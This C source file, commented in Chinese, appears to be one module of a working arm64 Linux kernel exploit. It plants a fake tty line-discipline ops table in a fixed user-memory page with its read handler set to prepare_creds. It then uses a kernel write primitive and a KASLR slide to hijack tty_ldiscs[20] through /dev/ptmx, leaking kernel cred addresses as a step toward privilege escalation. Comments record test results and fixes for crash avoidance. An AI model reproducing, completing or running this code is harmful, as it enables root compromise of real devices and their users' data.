/*
 * gl_ldisc.c — ldisc 通道实现（合并 ldisc_probe 与 v78 的 install_channel 两份重复代码）
 *
 * 假 ops 页布局（struct tty_ldisc_ops，arm64）：
 *   +0x00 magic      （摆设，0x5401）
 *   +0x08 name       = NULL
 *   +0x10 num        = GL_DISC_IDX   （tty_set_ldisc 会比对）
 *   +0x18 open       = NULL          ⇒ tty_ldisc_open 跳过
 *   +0x30 read       = prepare_creds ⇒ read() 返回新 cred 堆址
 *   +0x88 owner      = NULL          ⇒ try_module_get(NULL)=true
 *   +0x90 refcount   = 1
 */
#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif
#include "gl_ldisc.h"
#include "gl_common.h"
#include "gl_log.h"
#include "gl_prim.h"

#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

#ifndef TIOCSETD
#define TIOCSETD 0x5423
#endif

/* ★2026-10-25：假 ops 页在**用户内存**里，而内核退出进程时先拆 mm 再关 fd
 *   （do_exit: exit_mm → exit_files），于是 tty_release → tty_ldisc_release 会解引用
 *   **已经解除映射**的假 ops 页 ⇒ oops（实证 21:25 panic：tty_ldisc_release+0x68，
 *   故障地址 0x10005020 正是 GL_OPS_PAGE+0x20，*pte=0）。
 *   原先只有正常路径的 gl_ldisc_close() 会复原 TIOCSETD；被信号打死（timeout/Ctrl-C）时
 *   来不及跑 ⇒ 这里补 atexit + 信号处理，尽量保证"页还在的时候就先把 ldisc 换回 N_TTY"。 */
static int  gl_ldisc_installed_fd = -1;
static void gl_ldisc_restore_quiet(void)
{
    if (gl_ldisc_installed_fd < 0) return;
    int zero = 0;
    (void)ioctl(gl_ldisc_installed_fd, TIOCSETD, &zero);
    gl_ldisc_installed_fd = -1;
}
static void gl_ldisc_on_signal(int s)
{
    gl_ldisc_restore_quiet();
    _exit(128 + s);
}

#ifndef TIOCGETD
#define TIOCGETD 0x5424
#endif

static void put32(void *p, size_t off, unsigned v) { memcpy((char *)p + off, &v, 4); }
static void put64(void *p, size_t off, unsigned long v) { memcpy((char *)p + off, &v, 8); }

unsigned long gl_ldisc_tty_slot(unsigned long slide)
{
    return GL_TTY_LDISC_LOW + slide + GL_DISC_IDX * 8;
}

unsigned long gl_ldisc_prepare_creds(unsigned long slide)
{
    return GL_PREP_CREDS_LOW + slide;
}

/* 布置假 ops 页（幂等；若已布置则只刷新 read 指针） */
/* 反复写直到 T1==target（写真的落在目标上），否则下一轮从脏状态开始必然失败 */
unsigned long gl_last_t1(void);
/* ★已弃用（2026-11-04）：T1≠target 并不代表写失败（同日 cred 三/四写成功时 T1 也≠target），
 *   用 T1 当判据会把成功当失败。保留函数仅供诊断。 */
static int __attribute__((unused)) gl_write_hit(unsigned long target, unsigned long value, int tries)
{
    int i;
    for (i = 0; i < tries; i++) {
        int w = gl_write(target, value);
        if (w && gl_last_t1() == target) return 1;
    }
    return 0;
}

static int setup_ops_page(unsigned long prep)
{
    /* ★必须是 MAP_SHARED(memfd)，不能是 MAP_PRIVATE 匿名页：
     *   这一页同时充当写原语的"值页"——内核写路径会 `*(value+8) = R`，
     *   若该页在 fork 后是 COW 私有页，原子上下文里触发 COW fault 无法服务 ⇒ oops。
     *   共享页 fork 后父子同 PTE（AF 已置位），写入不产生 fault。
     *   旧版靠 v70i5 在子进程里重新 MAP_SHARED 覆盖掉，合并成单进程后必须在这里就做对。 */
    int mfd = (int)syscall(__NR_memfd_create, "gl_ops", 1);
    if (mfd < 0) { gl_warn("memfd(gl_ops) 失败 errno=%d", errno); return 0; }
    ftruncate(mfd, GL_PAGE_SZ);
    void *q = mmap((void *)GL_OPS_PAGE, GL_PAGE_SZ, PROT_READ | PROT_WRITE,
                   MAP_FIXED | MAP_SHARED, mfd, 0);
    close(mfd);
    if (q != (void *)GL_OPS_PAGE) {
        gl_warn("mmap 假 ops 页失败 errno=%d", errno);
        return 0;
    }
    memset(q, 0, GL_PAGE_SZ);            /* 预触发：PTE 必须已建 */
    /* 布局按**本机实测**（不是通用内核布局，别照搬上游结构体定义）：
     *   +0x00 magic（摆设）  +0x08 name  +0x10 num  +0x18 open
     *   +0x30 read = prepare_creds      +0x88 owner
     * 判据：read() 能返回 cred 堆址 ⇒ read 确实在 +0x30；open/close/flush_buffer
     * 全为 0 ⇒ tty_ldisc_open/close/flush 都走"指针为空则跳过"的分支。
     *
     * ★关于"假 ops 页会不会被内核 free"（评审关注点，结论：不会）：
     *   ① 子进程 _exit 关继承来的 ptmx 只是 fput() → f_count--；父进程仍持有同一
     *      struct file ⇒ f_count ≥ 1 ⇒ tty_release() 不执行 ⇒ 不进 tty_ldisc_put。
     *      （前提：父进程在子进程退出期间**始终持有该 fd**，所以子进程绝不能 close！）
     *   ② 即便执行到 tty_ldisc_put：它做的是 module_put(ld->ops->owner) + kfree(ld)，
     *      kfree 的是内核 kzalloc 的 struct tty_ldisc，**不是我们的用户页**——
     *      内核没有任何路径会 free 用户页。
     *   ③ module_put(NULL) 在 4.9 是 no-op（owner 置 0），所以连解引用都不会发生。
     *   ④ +0x90 那个 "refcount" **确实是** ops 的引用计数（本机 tty_ldisc_put
     *      反汇编：ldr w2,[x21,#0x90]; sub; str），但它不是安全保证的来源：
     *      put 根本到不了；即便到了，也只在递减后 kfree(ld)。真正保证是 ①②③。
     *      （注意这次读改写落在我们的用户页上 ⇒ 页必须 MAP_SHARED 且已预触发。） */
    put32(q, 0x00, 0x5401);      /* magic（本机布局有这一格，纯摆设） */
    put64(q, 0x08, 0);           /* name  = NULL */
    put32(q, 0x10, GL_DISC_IDX); /* num   = 20（tty_set_ldisc 比对） */
    put64(q, 0x18, 0);           /* open  = NULL ⇒ tty_ldisc_open 跳过 */
    put64(q, 0x30, prep);        /* read  = prepare_creds */
    put64(q, 0x88, 0);           /* owner = NULL ⇒ module_put/try_module_get 均为 no-op */
    put32(q, 0x90, 1);           /* 防御性填充，不作为安全依据（见上） */
    return 1;
}

int gl_ldisc_install(unsigned long tty20)
{
    for (int i = 0; i < GL_LDISC_INSTALL_TRIES; i++) {
        int r = gl_write(tty20, gl_kva_of(GL_OPS_PAGE));
        gl_info("ldisc 安装第 %d/%d 次：%s", i + 1, GL_LDISC_INSTALL_TRIES,
                r == 1 ? "命中" : "未中");
        if (r == 1) return 1;
    }
    return 0;
}

int gl_ldisc_open(unsigned long slide)
{
    unsigned long prep  = gl_ldisc_prepare_creds(slide);
    unsigned long tty20 = gl_ldisc_tty_slot(slide);

    gl_info("slide=%#lx  prepare_creds=%#lx  tty_ldiscs[%d]=%#lx",
            slide, prep, GL_DISC_IDX, tty20);

    if (!setup_ops_page(prep)) return -1;

    int fd = open("/dev/ptmx", O_RDWR | O_NOCTTY);
    if (fd < 0) { gl_warn("open /dev/ptmx 失败 errno=%d", errno); return -1; }

    gl_ldisc_installed_fd = fd;
    atexit(gl_ldisc_restore_quiet);
    signal(SIGTERM, gl_ldisc_on_signal);
    signal(SIGINT,  gl_ldisc_on_signal);
    signal(SIGHUP,  gl_ldisc_on_signal);
    signal(SIGQUIT, gl_ldisc_on_signal);

    /* ★端到端判据：不是"写原语报告命中"，而是 TIOCSETD 成功 **且** TIOCGETD==20。
     *   写原语的 T0/T1 都可能误报（实测：T1≠target 也可能写成功；反之也可能把
     *   tty_ldiscs[20] 写成一个内核指针，让 TIOCSETD "成功"但 num 是垃圾）。
     *   所以这里做"写 → 设 → 读回校验"，不过就重试。 */
    for (int attempt = 0; attempt < GL_LDISC_INSTALL_TRIES; attempt++) {
        int dv = GL_DISC_IDX;
        errno = 0;
        int r = ioctl(fd, TIOCSETD, &dv);

        if (r != 0) {
            gl_info("TIOCSETD(%d) = %d errno=%d ⇒ tty_ldiscs[%d] 还不是我们的页，写一次",
                    GL_DISC_IDX, r, errno, GL_DISC_IDX);
            /* ★★ 这里**不要**在指针写之前先写 0 清零槽位（2026-11-04 实测）：
             *   加了 `gl_write(tty20, 0)` 之后，ldisc 安装连续 6~12 次全败
             *   （指纹 T1 落到内核栈 0xffffffc0…，TIOCGETD 恒为 1）；
             *   删掉这一句后**第一次尝试就成功**（TIOCGETD=20）。
             *   原因：清零会多走一次 rb_erase，把 rt_mutex 的假对象落点搅乱，
             *   反而让后续"写指针"那一次找不到位置。与历史版本保持 1:1 即可。 */
            int w = gl_write(tty20, gl_kva_of(GL_OPS_PAGE));
            gl_info("  写原语返回 %s（仅参考）", w == 1 ? "命中" : "未命中");
            errno = 0;
            r = ioctl(fd, TIOCSETD, &dv);
            gl_info("  重试 TIOCSETD(%d) = %d errno=%d", GL_DISC_IDX, r, errno);
            if (r != 0) continue;
        }

        int back = -1;
        errno = 0;
        int r2 = ioctl(fd, TIOCGETD, &back);
        gl_info("  TIOCGETD = %d  ldisc_num=%d errno=%d", r2, back, errno);
        if (r2 == 0 && back == GL_DISC_IDX) {
            gl_info("★ ldisc 通道就绪（第 %d 次尝试）", attempt + 1);
            return fd;
        }
        gl_warn("  ldisc_num=%d ≠ %d（tty_ldiscs[%d] 被写成了别的东西）⇒ 重试",
                back, GL_DISC_IDX, GL_DISC_IDX);
    }

    gl_warn("ldisc 通道 %d 次尝试均失败", GL_LDISC_INSTALL_TRIES);
    gl_ldisc_close(fd);
    return -1;
}

unsigned long gl_ldisc_leak(int fd)
{
    char buf[16];
    errno = 0;
    ssize_t n = read(fd, buf, sizeof buf);
    /* tty_read 末尾是 sxtw x0,w19：只保留低 32 位并符号扩展。
     * cred 的 phys ≥ 2GB 时 bit31=1 ⇒ 返回负值，属正常，取低 32 位即可。 */
    unsigned long lo = (unsigned long)n & 0xffffffffUL;
    if (lo == 0xffffffffUL) return 0;
    return lo;
}

void gl_ldisc_close(int fd)
{
    if (fd < 0) return;
    int zero = 0;
    errno = 0;
    int r = ioctl(fd, TIOCSETD, &zero);
    gl_info("复原 TIOCSETD(0) = %d errno=%d", r, errno);
    close(fd);
}
